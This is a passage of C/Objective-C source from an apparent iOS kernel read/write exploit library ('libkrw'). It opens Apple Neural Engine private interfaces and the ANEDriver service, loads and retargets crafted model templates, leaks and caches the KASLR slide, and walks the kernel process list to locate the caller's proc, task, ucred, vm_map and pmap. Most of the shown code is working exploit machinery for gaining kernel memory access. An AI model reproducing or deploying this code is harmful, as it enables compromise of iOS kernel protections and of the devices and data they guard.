        if (lo >= gKsafe[i].lo && hi <= gKsafe[i].hi) { pthread_mutex_unlock(&gKsafeLock); return; }
    }
    if (gKsafeCount >= KRW_KSAFE_MAX) {
        // Merge overlapping/adjacent to make room.
        for (int i = 0; i < gKsafeCount; i++) {
            if (lo <= gKsafe[i].hi && hi >= gKsafe[i].lo) {
                if (lo < gKsafe[i].lo) gKsafe[i].lo = lo;
                if (hi > gKsafe[i].hi) gKsafe[i].hi = hi;
                pthread_mutex_unlock(&gKsafeLock); return;
            }
        }
        memmove(&gKsafe[0], &gKsafe[1], sizeof(gKsafe[0]) * (KRW_KSAFE_MAX - 1));
        gKsafeCount = KRW_KSAFE_MAX - 1;
    }
    gKsafe[gKsafeCount].lo = lo;
    gKsafe[gKsafeCount].hi = hi;
    gKsafeCount++;
    pthread_mutex_unlock(&gKsafeLock);
}

static void krw_ksafe_note(uint64_t va) {
    if (!krw_is_kernel_va(va)) return;
    uint64_t page = lara_profile_is_wide_va() ? lara_profile_normalize_ptr(va) : va;
    page &= ~0x3fffULL;
    krw_ksafe_add_range(page, page + 0x4000ULL);
}

static int krw_ksafe_check(uint64_t va) {
    if (!krw_is_kernel_va(va)) return 0;
    uint64_t norm = lara_profile_is_wide_va() ? lara_profile_normalize_ptr(va) : va;
    pthread_mutex_lock(&gKsafeLock);
    int ok = 0;
    for (int i = 0; i < gKsafeCount; i++) {
        if (norm >= gKsafe[i].lo && norm < gKsafe[i].hi) { ok = 1; break; }
    }
    int haveSnapshot = gKsafeCount > 0;
    pthread_mutex_unlock(&gKsafeLock);
    // Before the snapshot exists (early init) fall back to canonical VA check.
    return haveSnapshot ? ok : 1;
}

int krw_is_mapped(uint64_t va) {
    return krw_ksafe_check(va);
}

// ---------------------------------------------------------------------------
// Init / walk
// ---------------------------------------------------------------------------
static int krw_proc_from_head(uint64_t head, uint32_t mypid, const char *selfname,
                              uint64_t *out_proc, uint64_t *out_task,
                              uint64_t *out_proc_ro, uint64_t *out_ucred,
                              uint64_t *out_vm_map, uint64_t *out_pmap,
                              int log_walk) {
    uint64_t proc = head;
    int saw = 0;
    for (int i = 0; i < 4096 && krw_is_kptr(proc); i++) {
        if (!krw_ksafe_check(proc)) {
            if (log_walk) krw_always_log("[libkrw] proc walk ksafe reject proc=0x%llx i=%d", (unsigned long long)proc, i);
            break;
        }
        saw++;
        uint32_t pid = 0;
        if (kread32(proc + off_proc_p_pid, &pid)) {
            if (log_walk) krw_always_log("[libkrw] proc walk pid read failed proc=0x%llx i=%d", (unsigned long long)proc, i);
            return -3;
        }
        int match = (pid == mypid);
        if (!match && selfname && selfname[0]) {
            char nm[32] = {0};
            if (kread_buf(proc + off_proc_p_name, nm, sizeof(nm) - 1) == 0) {
                nm[sizeof(nm) - 1] = 0;
                if (strcmp(nm, selfname) == 0) match = 1;
            }
        }
        if (log_walk && i < 6) {
            krw_always_log("[libkrw] proc walk i=%d proc=0x%llx pid=%u%s",
                           i, (unsigned long long)proc, pid, match ? " MATCH" : "");
        }
        if (match) {
            uint64_t raw_pr = 0;
            if (kread64(proc + off_proc_p_proc_ro, &raw_pr)) return -4;
            uint64_t proc_ro = krw_norm_ptr(raw_pr);
            if (!krw_is_kptr(proc_ro)) return -5;
            uint64_t task = 0, ucred = 0, vm_map = 0, pmap = 0;
            if (kread64(proc_ro + off_proc_ro_pr_task, &task) ||
                kread64(proc_ro + off_proc_ro_p_ucred, &ucred)) return -6;
            task = krw_norm_ptr(task); ucred = krw_norm_ptr(ucred);
            if (!krw_is_kptr(task) || !krw_is_kptr(ucred)) return -7;
            if (kread64(task + off_task_map, &vm_map)) return -8;
            vm_map = krw_norm_ptr(vm_map);
            if (!krw_is_kptr(vm_map)) return -9;
            if (!gProfileExtra.vm_map_pmap ||
                kread64(vm_map + gProfileExtra.vm_map_pmap, &pmap)) return -10;
            pmap = krw_norm_ptr(pmap);
            if (!krw_is_kptr(pmap)) return -11;
            if (out_proc) *out_proc = proc;
            if (out_task) *out_task = task;
            if (out_proc_ro) *out_proc_ro = proc_ro;
            if (out_ucred) *out_ucred = ucred;
            if (out_vm_map) *out_vm_map = vm_map;
            if (out_pmap) *out_pmap = pmap;
            return 0;
        }
        uint64_t raw_next = 0;
        if (kread64(proc + off_proc_p_list_le_next, &raw_next)) return -12;
        uint64_t next = krw_norm_ptr(raw_next);
        if (log_walk && i < 6) {
            krw_always_log("[libkrw] proc walk i=%d raw_next=0x%llx next=0x%llx",
                           i, (unsigned long long)raw_next, (unsigned long long)next);
        }
        if (!next || next == proc) break;
        proc = next;
    }
    if (log_walk) krw_always_log("[libkrw] proc walk ended saw=%d head=0x%llx", saw, (unsigned long long)head);
    return -13;
}

static int krw_find_proc_profile(uint64_t *out_proc, uint64_t *out_task,
                                 uint64_t *out_proc_ro, uint64_t *out_ucred,
                                 uint64_t *out_vm_map, uint64_t *out_pmap) {
    if (!gProfileExtra.allproc) return -1;
    uint32_t mypid = (uint32_t)krw_sys_getpid();
    const char *selfname = getprogname();
    uint64_t raw = 0;
    if (kread64(gProfileExtra.allproc + gCtx.slide, &raw)) return -2;
    uint64_t proc = krw_norm_ptr(raw);
    krw_always_log("[libkrw] proc head allproc=0x%llx raw=0x%llx norm=0x%llx pid=%u name=%s",
                   (unsigned long long)(gProfileExtra.allproc + gCtx.slide),
                   (unsigned long long)raw, (unsigned long long)proc, mypid,
                   selfname ? selfname : "?");
    if (raw == KRW_HEADER_MAGIC) {
        krw_always_log("[libkrw] proc walk: allproc read returned static-base magic; read model T patch suspect");
    }
    if (krw_is_kptr(proc)) {
        int r = krw_proc_from_head(proc, mypid, selfname,
                                   out_proc, out_task, out_proc_ro, out_ucred,
                                   out_vm_map, out_pmap, 1);
        if (r == 0) return 0;
    }
    // Fallback: kernproc symbol can point at the same process list on builds
    // where the allproc symbol/head is not usable from the read model.
    if (gProfileExtra.kernproc) {
        uint64_t kraw = 0;
        if (kread64(gProfileExtra.kernproc + gCtx.slide, &kraw) == 0) {
            uint64_t kproc = krw_norm_ptr(kraw);
            krw_always_log("[libkrw] proc head kernproc=0x%llx raw=0x%llx norm=0x%llx",
                           (unsigned long long)(gProfileExtra.kernproc + gCtx.slide),
                           (unsigned long long)kraw, (unsigned long long)kproc);
            if (krw_is_kptr(kproc)) {
                int r = krw_proc_from_head(kproc, mypid, selfname,
                                           out_proc, out_task, out_proc_ro, out_ucred,
                                           out_vm_map, out_pmap, 1);
                if (r == 0) return 0;
            }
        }
    }
    return -13;
}

static void krw_cleanup_dir_prefix(const char *dir, const char *prefix) {
    if (!dir || !dir[0] || !prefix) return;
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *e;
    size_t plen = strlen(prefix);
    while ((e = readdir(d)) != NULL) {
        if (strncmp(e->d_name, prefix, plen) != 0) continue;
        char path[PATH_MAX];
        snprintf(path, sizeof(path), "%s/%s", dir, e->d_name);
        unlink(path);
    }
    closedir(d);
}

static void krw_cleanup_stale_files(void) {
    if (gTmpDir[0]) krw_cleanup_dir_prefix(gTmpDir, "krw_");
    if (gLeakDir[0]) krw_cleanup_dir_prefix(gLeakDir, "leak_");
    if (gDocsDir[0]) krw_cleanup_dir_prefix(gDocsDir, "debug_leak_");
}

static int krw_init_open(void) {
    void *ane=dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine",RTLD_NOW|RTLD_GLOBAL);
    if (!ane) return -1;
    gANEModel=objc_getClass("_ANEModel");
    gSandboxHelper=objc_getClass("_ANESandboxingHelper");
    gANEDaemonConn=objc_getClass("_ANEDaemonConnection");
    if (!gANEModel || !gANEDaemonConn) return -2;
    gKeep=[[NSMutableArray alloc] init];
    gDaemonConn = krw_new_daemon_conn();
    if (!gDaemonConn) return -3;
    {
        SEL sLoad=sel_registerName("loadModel:sandboxExtension:options:qos:withReply:");
        SEL sUnload=sel_registerName("unloadModel:options:qos:withReply:");
        Method mLoad=class_getInstanceMethod(gANEDaemonConn,sLoad);
        Method mUnload=class_getInstanceMethod(gANEDaemonConn,sUnload);
        krw_log("[libkrw] loadEnc=%s", mLoad?method_getTypeEncoding(mLoad):"(none)");
        krw_log("[libkrw] unloadEnc=%s", mUnload?method_getTypeEncoding(mUnload):"(none)");
    }
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("ANEDriver"));
    if (!svc) return -4;
    kern_return_t kr=IOServiceOpen(svc,mach_task_self(),1,&gConn);
    IOObjectRelease(svc);
    if (kr!=KERN_SUCCESS || gConn==MACH_PORT_NULL) return -5;
    uint32_t subtype = gProfileExtra.hwx_cpusubtype;
    gCloneTransportAvailable = 0;
    gUseCloneTransport = 0;
    gCloneArch[0] = 0;
    gCloneToken[0] = 0;
    if (krw_clone_arch_for_subtype(subtype, gCloneArch, sizeof(gCloneArch),
                                   gCloneToken, sizeof(gCloneToken))) {
        Class clientClass = objc_getClass("_ANEClient");
        Class qosClass = objc_getClass("_ANEQoSMapper");
        SEL sShared = sel_registerName("sharedConnection");
        SEL sQos = sel_registerName("aneDefaultTaskQoS");
        id client = nil;
        uint32_t qos = 0;
        if (clientClass && [clientClass respondsToSelector:sShared]) {
            @try { client = ((id(*)(id,SEL))objc_msgSend)((id)clientClass, sShared); }
            @catch (NSException *e) { client = nil; }
        }
        if (qosClass && [qosClass respondsToSelector:sQos]) {
            @try { qos = ((unsigned int(*)(id,SEL))objc_msgSend)((id)qosClass, sQos); }
            @catch (NSException *e) { qos = 0; }
        }
        SEL sCompile = sel_registerName("compileModel:options:qos:error:");
        SEL sConn = sel_registerName("connectionForLoadingModel:options:");
        SEL sUnload = sel_registerName("unloadModel:options:qos:error:");
        SEL sModelC = sel_registerName("modelAtURL:key:mpsConstants:");
        BOOL ok = client && [client respondsToSelector:sCompile] &&
                  [client respondsToSelector:sConn] && [client respondsToSelector:sUnload] &&
                  [gANEModel respondsToSelector:sModelC] &&
                  krw_clone_mlir(0) != nil && krw_clone_mlir(1) != nil;
        if (ok) {
            gANEClient = client;
            if (gKeep && client) [gKeep addObject:client];
            gANEQoS = qos ? qos : 21;
            gCloneTransportAvailable = 1;
            // H12/H13 (subtypes 3/4) are not supported by the H11 aned
            // Mach-O patcher, so the trusted clone path is required. Other
            // subtypes keep direct first and fall back to clone on failure.
            if (subtype == 3 || subtype == 4) {
                gUseCloneTransport = 1;
                krw_always_log("[libkrw] compiler-clone transport enabled subtype=%u arch=%s token=%s qos=%u",
                               subtype, gCloneArch, gCloneToken, gANEQoS);
            } else {
                krw_always_log("[libkrw] compiler-clone transport available subtype=%u arch=%s token=%s (direct preferred)",
                               subtype, gCloneArch, gCloneToken);
            }
        } else if (subtype == 3 || subtype == 4) {
            krw_always_log("[libkrw] compiler-clone transport unavailable (subtype=%u); using direct",
                           subtype);
            gANEClient = nil;
        }
    }
    return 0;
}

static void krw_apply_h13_template_offsets(void) {
    // Native h13g-compiled templates have the extra T=5 bss op at index 0 and
    // shifted __RUNTIME layout; these are structural offsets into our bundled
    // f2leak_tpl_h13.hwx / leak23_h13.hwx (not device offsets).
    gProfileExtra.po_r_p_x21_lo = 0x4310;
    gProfileExtra.po_r_p_x21_hi = 0x4444;
    gProfileExtra.po_r_p_x20_add = 0x4578;
    gProfileExtra.po_r_p_x28_add = 0x46ac;
    gProfileExtra.po_r_v64_lo = 0x4348;
    gProfileExtra.po_r_v64_hi = 0x447c;
    gProfileExtra.po_r_delta20 = 0x45cc;
    gProfileExtra.po_r_delta28 = 0x4700;
    gProfileExtra.po_w_p_x20_lo = 0x4310;
    gProfileExtra.po_w_p_x20_hi = 0x4444;
    gProfileExtra.po_w_p_x21_lo = 0x4578;
    gProfileExtra.po_w_p_x21_hi = 0x46ac;
    gProfileExtra.po_w_p_x28_add = 0x47e0;
    gProfileExtra.po_w_p_x20_add = 0x4914;
    gProfileExtra.po_w_x20_lo_value = 0x4348;
    gProfileExtra.po_w_x20_lo_zero = 0x4364;
    gProfileExtra.po_w_x20_hi_value = 0x447c;
    gProfileExtra.po_w_x20_hi_zero = 0x4498;
    gProfileExtra.po_w_x21_lo_value = 0x45b0;
    gProfileExtra.po_w_x21_lo_zero = 0x45cc;
    gProfileExtra.po_w_x21_hi_value = 0x46e4;
    gProfileExtra.po_w_x21_hi_zero = 0x4700;
    gProfileExtra.po_w_x28_add_zero = 0x4818;
    gProfileExtra.po_w_x28_add_value = 0x4834;
    gProfileExtra.po_w_x20_add_zero = 0x494c;
    gProfileExtra.po_w_x20_add_zero2 = 0x4968;
}

static int gProfilePatchBackupValid = 0;
static lara_profile_extra_t gProfilePatchBackup;

static int krw_load_template_family(NSString *family) {
    NSBundle *b = [NSBundle mainBundle];
    if (!family.length) family = @"h17";
    BOOL h17 = [family isEqualToString:@"h17"];
    NSString *base21 = h17 ? @"f2leak_tpl" : [NSString stringWithFormat:@"f2leak_tpl_%@", family];
    NSString *base23 = h17 ? @"leak23" : [NSString stringWithFormat:@"leak23_%@", family];
    NSString *p21 = [b pathForResource:base21 ofType:@"hwx"];
    NSString *p23 = [b pathForResource:base23 ofType:@"hwx"];
    if (!p21) p21 = [NSString stringWithFormat:@"%s/%@.hwx", gDocsDir, base21.UTF8String];
    if (!p23) p23 = [NSString stringWithFormat:@"%s/%@.hwx", gDocsDir, base23.UTF8String];
    NSData *d21 = [NSData dataWithContentsOfFile:p21];
    NSData *d23 = [NSData dataWithContentsOfFile:p23];
    if (!d21 || d21.length < 0x4800 || !d23 || d23.length < 0x4800) {
        krw_always_log("[libkrw] template family=%s unavailable p21=%s p23=%s",
                       family.UTF8String, p21 ? "yes" : "no", p23 ? "yes" : "no");
        return -1;
    }
    if (gProfileExtra.ane_template_has_hash) {
        unsigned char h21[CC_SHA256_DIGEST_LENGTH] = {0}, h23[CC_SHA256_DIGEST_LENGTH] = {0};
        CC_SHA256(d21.bytes, (CC_LONG)d21.length, h21);
        CC_SHA256(d23.bytes, (CC_LONG)d23.length, h23);
        BOOL m21 = memcmp(h21, gProfileExtra.ane_template_sha256, 32) == 0;
        BOOL m23 = memcmp(h23, gProfileExtra.ane_template_sha256, 32) == 0;
        if (!m21 && !m23) {
            krw_always_log("[libkrw] hwx template sha256 mismatch family=%s (signed profile binding)", family.UTF8String);
            return -1;
        }
        if (gProfileExtra.ane_template_size &&
            gProfileExtra.ane_template_size != d21.length &&
            gProfileExtra.ane_template_size != d23.length) {
            krw_always_log("[libkrw] hwx template size mismatch family=%s size=%llu len21=%lu len23=%lu",
                           family.UTF8String, (unsigned long long)gProfileExtra.ane_template_size,
                           (unsigned long)d21.length, (unsigned long)d23.length);
            return -1;
        }
        krw_always_log("[libkrw] hwx template sha256 verified family=%s", family.UTF8String);
    }
    if (!gProfilePatchBackupValid) {
        memcpy(&gProfilePatchBackup, &gProfileExtra, sizeof(gProfileExtra));
        gProfilePatchBackupValid = 1;
    } else {
        // restore profile template offsets before applying a different family
        memcpy(&gProfileExtra, &gProfilePatchBackup, sizeof(gProfileExtra));
    }
    gTpl21 = [NSMutableData dataWithData:d21];
    gTpl23 = [NSMutableData dataWithData:d23];
    uint32_t src21 = 0, src23 = 0, magic21 = 0, magic23 = 0, cpu21 = 0, cpu23 = 0;
    memcpy(&src21, (const uint8_t *)gTpl21.bytes + 8, 4);
    memcpy(&src23, (const uint8_t *)gTpl23.bytes + 8, 4);
    memcpy(&magic21, (const uint8_t *)gTpl21.bytes, 4);
    memcpy(&magic23, (const uint8_t *)gTpl23.bytes, 4);
    memcpy(&cpu21, (const uint8_t *)gTpl21.bytes + 4, 4);
    memcpy(&cpu23, (const uint8_t *)gTpl23.bytes + 4, 4);
    if (magic21 != 0xbeefface || magic23 != 0xbeefface ||
        cpu21 != 0x80 || cpu23 != 0x80 || src21 != src23) {
        krw_always_log("[libkrw] hwx template header invalid family=%s m21=0x%x m23=0x%x c21=0x%x c23=0x%x s21=%u s23=%u",
                       family.UTF8String, magic21, magic23, cpu21, cpu23, src21, src23);
        gTpl21 = nil; gTpl23 = nil;
        return -1;
    }
    // Validate signed-profile template patch fields against the actual
    // template bounds before any patch is applied (profile-field validation).
    {
        size_t tlen = gTpl21.length < gTpl23.length ? gTpl21.length : gTpl23.length;
        uint32_t offs[] = {
            gProfileExtra.at_store_offset,
            gProfileExtra.at_slots_x20_lo, gProfileExtra.at_slots_x20_hi,
            gProfileExtra.at_slots_x21_lo, gProfileExtra.at_slots_x21_hi,
            gProfileExtra.at_slots_x28_lo, gProfileExtra.at_slots_x28_hi,
            gProfileExtra.at_slots_x20_add, gProfileExtra.at_slots_x28_add,
            gProfileExtra.at_read_resource_offset, gProfileExtra.at_read_pointer_offset,
            gProfileExtra.at_read_final_offset,
            gProfileExtra.po_r_p_x21_lo, gProfileExtra.po_r_p_x21_hi,
            gProfileExtra.po_r_p_x20_add, gProfileExtra.po_r_p_x28_add,
            gProfileExtra.po_w_p_x20_lo, gProfileExtra.po_w_p_x20_hi,
            gProfileExtra.po_w_p_x21_lo, gProfileExtra.po_w_p_x21_hi,
            gProfileExtra.po_w_p_x28_add, gProfileExtra.po_w_p_x20_add,
        };
        int bad = 0;
        for (size_t i = 0; i < sizeof(offs)/sizeof(offs[0]); i++) {
            if (!offs[i] || (size_t)offs[i] + 8 > tlen) { bad = 1; break; }
        }
        if (bad) {
            krw_always_log("[libkrw] hwx template profile field validation failed family=%s tlen=%zu",
                           family.UTF8String, tlen);
            gTpl21 = nil; gTpl23 = nil;
            return -1;
        }
    }
    uint32_t dst = gProfileExtra.hwx_cpusubtype;
    if (dst && dst != src21) {
        memcpy((uint8_t *)gTpl21.mutableBytes + 8, &dst, 4);
        memcpy((uint8_t *)gTpl23.mutableBytes + 8, &dst, 4);
        krw_always_log("[libkrw] hwx template family=%s retarget src=%u dst=%u",
                       family.UTF8String, src21, dst);
    } else {
        krw_always_log("[libkrw] hwx template family=%s subtype src=%u profile=%u",
                       family.UTF8String, src21, dst);
    }
    if (src21 == 4) {
        krw_apply_h13_template_offsets();
        krw_always_log("[libkrw] h13 native templates selected (%s/%s) len21=%lu len23=%lu offsets=0x4310/0x45cc",
                       base21.UTF8String, base23.UTF8String,
                       (unsigned long)gTpl21.length, (unsigned long)gTpl23.length);
    } else {
        krw_always_log("[libkrw] native templates selected family=%s (%s/%s) len21=%lu len23=%lu",
                       family.UTF8String, base21.UTF8String, base23.UTF8String,
                       (unsigned long)gTpl21.length, (unsigned long)gTpl23.length);
    }
    gTemplatesH15 = [family isEqualToString:@"h15"] ? 1 : 0;
    return 0;
}

static int krw_validate_sealed_templates(void) {
    if (!gProfileExtra.templates_valid) return 0; // legacy profile without sealed catalog
    NSBundle *b = [NSBundle mainBundle];
    struct { const char *name; uint64_t size; const uint8_t *sha; } bind[4] = {
        { gProfileExtra.templates_read_name, gProfileExtra.templates_read_size, gProfileExtra.templates_read_sha },
        { gProfileExtra.templates_write_name, gProfileExtra.templates_write_size, gProfileExtra.templates_write_sha },
        { gProfileExtra.templates_exact_name, gProfileExtra.templates_exact_size, gProfileExtra.templates_exact_sha },
        { gProfileExtra.templates_zero_name, gProfileExtra.templates_zero_size, gProfileExtra.templates_zero_sha },
    };
    for (int i = 0; i < 4; i++) {
        NSString *nm = [NSString stringWithUTF8String:bind[i].name];
        NSString *p = nil;
        if ([nm.pathExtension length] == 0) {
            p = [b pathForResource:nm ofType:@"hwx" inDirectory:@"terminus_templates"];
            if (!p) p = [b pathForResource:nm ofType:@"hwx"];
        }
        if (!p) p = [b pathForResource:nm ofType:nil inDirectory:@"terminus_templates"];
        if (!p) p = [b pathForResource:nm ofType:nil];
        if (!p) p = [NSString stringWithFormat:@"%s/terminus_templates/%@.hwx", gDocsDir, nm];
        NSData *d = p ? [NSData dataWithContentsOfFile:p] : nil;
        if (!d || d.length != bind[i].size) {
            krw_always_log("[libkrw] SEALED_TEMPLATE missing/size mismatch name=%s expected=%llu got=%lu",
                           bind[i].name, (unsigned long long)bind[i].size, (unsigned long)d.length);
            return -1;
        }
        unsigned char h[CC_SHA256_DIGEST_LENGTH] = {0};
        CC_SHA256(d.bytes, (CC_LONG)d.length, h);
        if (memcmp(h, bind[i].sha, 32) != 0) {
            krw_always_log("[libkrw] SEALED_TEMPLATE sha256 mismatch name=%s", bind[i].name);
            return -1;
        }
    }
    krw_always_log("[libkrw] SEALED_TEMPLATE catalog verified (read/write/exact/zero size+sha256)");
    return 0;
}

static int krw_load_templates(void) {
    uint32_t subtype = gProfileExtra.hwx_cpusubtype;
    const char *family = "h17";
    switch (subtype) {
        case 4: family = "h13"; break;
        case 5: family = "h14"; break;
        case 6: family = "h15"; break;
        case 7: family = "h16"; break;
        case 9: family = "h17"; break;
        case 10: case 11: family = "h18"; break;
        default: family = "h17"; break;
    }
    if (krw_load_template_family([NSString stringWithUTF8String:family]) == 0) return 0;
    if (strcmp(family, "h17") != 0) {
        krw_always_log("[libkrw] template family=%s unavailable; falling back to h17-retargeted templates", family);
        if (krw_load_template_family(@"h17") == 0) return 0;
    }
    return -1;
}

void krw_set_verbose(int v) { gVerbose = v; }
void krw_set_auto_unload(int v) { gAutoUnload = v; }
int krw_load_count(void) { return gLoadCount; }


static void krw_boot_key(char *out, size_t n) {
    struct timeval bt = {0};
    size_t sz = sizeof(bt);
    sysctlbyname("kern.boottime", &bt, &sz, NULL, 0);
    char build[64] = {0}; sz = sizeof(build);
    sysctlbyname("kern.osversion", build, &sz, NULL, 0);
    char machine[64] = {0}; sz = sizeof(machine);
    sysctlbyname("hw.machine", machine, &sz, NULL, 0);
    snprintf(out, n, "bt-%lld-%06d|%s|%s", (long long)bt.tv_sec, (int)bt.tv_usec, build, machine);
}

static int krw_slide_cache_load(uint64_t *slide, uint64_t *C) {
    char path[PATH_MAX];
    snprintf(path, sizeof(path), "%s/krw_slide_cache.txt", gDocsDir);
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    char key[256] = {0}, cur[256] = {0};
    unsigned long long s = 0, c = 0;
    int n = fscanf(f, "%255s\n%llx %llx\n", key, &s, &c);
    fclose(f);
    if (n != 3) { krw_always_log("[libkrw] slide cache parse fail n=%d", n); return -2; }
    krw_boot_key(cur, sizeof(cur));
    if (strcmp(key, cur) != 0) { krw_always_log("[libkrw] slide cache key mismatch file=%s cur=%s", key, cur); return -3; }
    if (s == 0 || s >= 0x100000000ULL || (s & 0x3fffULL)) { krw_always_log("[libkrw] slide cache range fail s=0x%llx", s); return -4; }
    if (slide) *slide = (uint64_t)s;
    if (C) *C = (uint64_t)c;
    return 0;
}

static void krw_slide_cache_store(uint64_t slide, uint64_t C) {
    char path[PATH_MAX], tmp[PATH_MAX], key[256];
    krw_boot_key(key, sizeof(key));
    snprintf(path, sizeof(path), "%s/krw_slide_cache.txt", gDocsDir);
    snprintf(tmp, sizeof(tmp), "%s/krw_slide_cache.tmp", gDocsDir);
    FILE *f = fopen(tmp, "w");
    if (!f) return;
    fprintf(f, "%s\n%llx %llx\n", key, (unsigned long long)slide, (unsigned long long)C);
    fclose(f);
    rename(tmp, path);
}

static int krw_seed_from_args(uint64_t *slide) {
    NSArray<NSString *> *args = NSProcessInfo.processInfo.arguments;
    NSUInteger idx = [args indexOfObject:@"-krwslide"];
    if (idx == NSNotFound || idx + 1 >= args.count) return -1;
    const char *s = args[idx + 1].UTF8String;
    if (!s || !s[0]) return -2;
    char *end = NULL;
    unsigned long long v = strtoull(s, &end, 0);
    if (!end || *end || v == 0 || v >= 0x100000000ULL || (v & 0x3fffULL)) return -3;
    if (slide) *slide = (uint64_t)v;
    return 0;
}

static void krw_atexit_cleanup(void) {
    krw_socket_close();
}

void krw_request_cancel(void) { gKrwCancelRequested = 1; }
void krw_clear_cancel(void) { gKrwCancelRequested = 0; }
int krw_cancel_requested(void) { return gKrwCancelRequested; }

int krw_init(void) {
    if (gInited) return 0;
    if (gSockActive && !gSockFaulted) {
        krw_always_log("[libkrw] INIT_RETAINED carrier still active; reusing existing context");
        gInited = 1;
        return 0;
    }
    if (gKrwCancelRequested) return -99;
    gConnRotations = 0;
    gModelLoadsSinceSettle = 0;
    gUseCloneTransport = 0;
    gCloneTransportAvailable = 0;
    gCloneArch[0] = 0;
    gCloneToken[0] = 0;
    gANEClient = nil;
    gProfilePatchBackupValid = 0;
    double t_init0=krw_now();
    memset(&gCtx,0,sizeof(gCtx));
    gKrwMteCarrierOnly = 0;
    gKrwMteDegraded = 0;
    krw_ksafe_reset();
    if (!gProfileExtra.static_kernel_base || !gProfileExtra.text_exec_base ||
        !gProfileExtra.image_size || !gProfileExtra.allproc ||
        !gProfileExtra.ane_helper || !gProfileExtra.ane_consumer ||
        !gProfileExtra.ane_immediate_caller || !gProfileExtra.host_stats_umull_site ||
        !gProfileExtra.ane_template_valid) {
        krw_always_log("[libkrw] KRW_ERROR PROFILE_INCOMPLETE code=-2 ane_template=%d",
                       gProfileExtra.ane_template_valid ? 1 : 0);
        return -2;
    }
    for (int i = 0; i < 16; i++) g_leak_lrs[i] = 0;
    if (gProfileExtra.slide_pin_valid) {
        uint32_t nc = gProfileExtra.slide_candidate_count; if (nc > 16) nc = 16;
        for (uint32_t i = 0; i < nc; i++) g_leak_lrs[i] = gProfileExtra.slide_candidates_low36[i];
    }
    krw_progress(0.04, "Loading ANE interface");
    uint64_t staticBase = gProfileExtra.static_kernel_base;
    uint64_t filesetBase = staticBase - 0x8000ULL;
    NSArray *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES);
    if (!docs.count) return -1;
    snprintf(gDocsDir,sizeof(gDocsDir),"%s",[docs.firstObject UTF8String]);
    snprintf(gTmpDir,sizeof(gTmpDir),"%s/krw_tmp",gDocsDir);
    snprintf(gLeakDir,sizeof(gLeakDir),"%s/krw_leak",gDocsDir);
    mkdir(gTmpDir,0755); mkdir(gLeakDir,0755);
    snprintf(gFwPath,sizeof(gFwPath),"%s/krw_tmp",gDocsDir);
    krw_cleanup_stale_files();
    int r=krw_init_open();
    if (r) { krw_always_log("[libkrw] KRW_ERROR LOAD_FAIL code=%d", r); return r; }
    krw_socket_install_signal_cleanup();
    if (gKrwCancelRequested) return -99;
    krw_progress(0.08, "Loading ANE templates");
    if (krw_load_templates()) { krw_always_log("[libkrw] KRW_ERROR LOAD_FAIL code=-6 templates"); return -6; }
    if (krw_validate_sealed_templates() != 0) {
        krw_always_log("[libkrw] KRW_ERROR PROFILE_INVARIANT code=-15 sealed template binding failed");
        return -15;
    }
    if (gKrwCancelRequested) return -99;
    uint64_t slide=0, C=0;
    int haveCandidate = 0;
    if (krw_slide_cache_load(&slide, &C) == 0) {
        haveCandidate = 1;
        krw_always_log("[libkrw] SLIDE_CACHE HIT slide=0x%llx C=0x%llx", (unsigned long long)slide, (unsigned long long)C);
    } else if (krw_seed_from_args(&slide) == 0) {
        haveCandidate = 1; C = 0;
        krw_always_log("[libkrw] SLIDE_SEED slide=0x%llx", (unsigned long long)slide);
    }
    if (haveCandidate) {
        gCtx.slide = slide;
        gCtx.kernel_base = filesetBase + slide;
        uint64_t sb = staticBase + slide;
        uint64_t fb = filesetBase + slide;
        int verified = 0;
        if (C) {
            gCtx.C = C; gCtx.ready = 1;
            for (int attempt = 0; attempt < 3 && !verified; attempt++) {
                uint64_t vs = 0, vf = 0;
                if (kread64(sb, &vs) == 0 && vs == KRW_HEADER_MAGIC &&
                    kread64(fb, &vf) == 0 && vf == KRW_HEADER_MAGIC) verified = 1;
                else usleep(50000);
            }
        } else {
            gCtx.ready = 1;
            uint64_t out80 = 0;
            if (krw_read_once_raw(sb, &out80) == 0) {
                uint64_t c2 = out80 - KRW_HEADER_MAGIC;
                gCtx.C = c2;
                uint64_t vf = 0;
                if (kread64(fb, &vf) == 0 && vf == KRW_HEADER_MAGIC) { C = c2; verified = 1; }
            }
        }
        if (verified) {
            if (!C) C = gCtx.C;
            krw_always_log("[libkrw] SLIDE_CACHE VERIFIED slide=0x%llx C=0x%llx", (unsigned long long)slide, (unsigned long long)C);
            if (krw_slide_cache_load(&slide, &C) != 0) krw_slide_cache_store(slide, C);
        } else {
            krw_always_log("[libkrw] SLIDE_CACHE STALE/MISMATCH slide=0x%llx C=0x%llx", (unsigned long long)slide, (unsigned long long)C);
            gCtx.ready = 0; gCtx.C = 0; haveCandidate = 0;
        }
    }
    if (!haveCandidate) {
        const char *pref = gProfileExtra.slide_leak_valid ? gProfileExtra.slide_leak_preferred : "none";
        if (!gProfileExtra.slide_leak_valid || strcmp(pref, "none") == 0) {
            krw_always_log("[libkrw] KRW_ERROR SLIDE_LEAK_UNAVAILABLE code=-13 preferred=%s",
                           pref);
            krw_progress(0.20, "No KASLR leak trigger on this iOS build — seed/cache required");
            return -13;
        }
        if (strcmp(pref, "lzfse_bvxn") != 0 || !gProfileExtra.slide_leak_lzfse_available) {
            krw_always_log("[libkrw] KRW_ERROR SLIDE_LEAK_UNAVAILABLE code=-12 preferred=%s",
                           pref);
            krw_progress(0.20, "Slide leak trigger unavailable — see log");
            return -12;
        }
        int loops=0,hits=0;
        double t_pin0=krw_now();
        int prc = krw_pin_slide(&slide,&loops,&hits);
        if (prc) {
            if (prc == -99) return -99;
            if (prc == -4) {
                krw_always_log("[libkrw] KRW_ERROR LEAK_UNAVAILABLE code=-12");
                return -12;
            }
            krw_always_log("[libkrw] KRW_ERROR SLIDE_FAIL code=-7");
            return -7;
        }
        krw_log("[libkrw] pin done in %.1f ms loops=%d hits=%d",(krw_now()-t_pin0)*1000.0,loops,hits);
        uint64_t candList[8]; int candN = 0;
        candList[candN++] = slide;
        for (int i = 0; i < gPinAltCount && candN < 8; i++) {
            uint64_t cs = gPinAltSlides[i];
            if (!cs) continue;
            int dup = 0;
            for (int j = 0; j < candN; j++) if (candList[j] == cs) { dup = 1; break; }
            if (!dup) candList[candN++] = cs;
        }
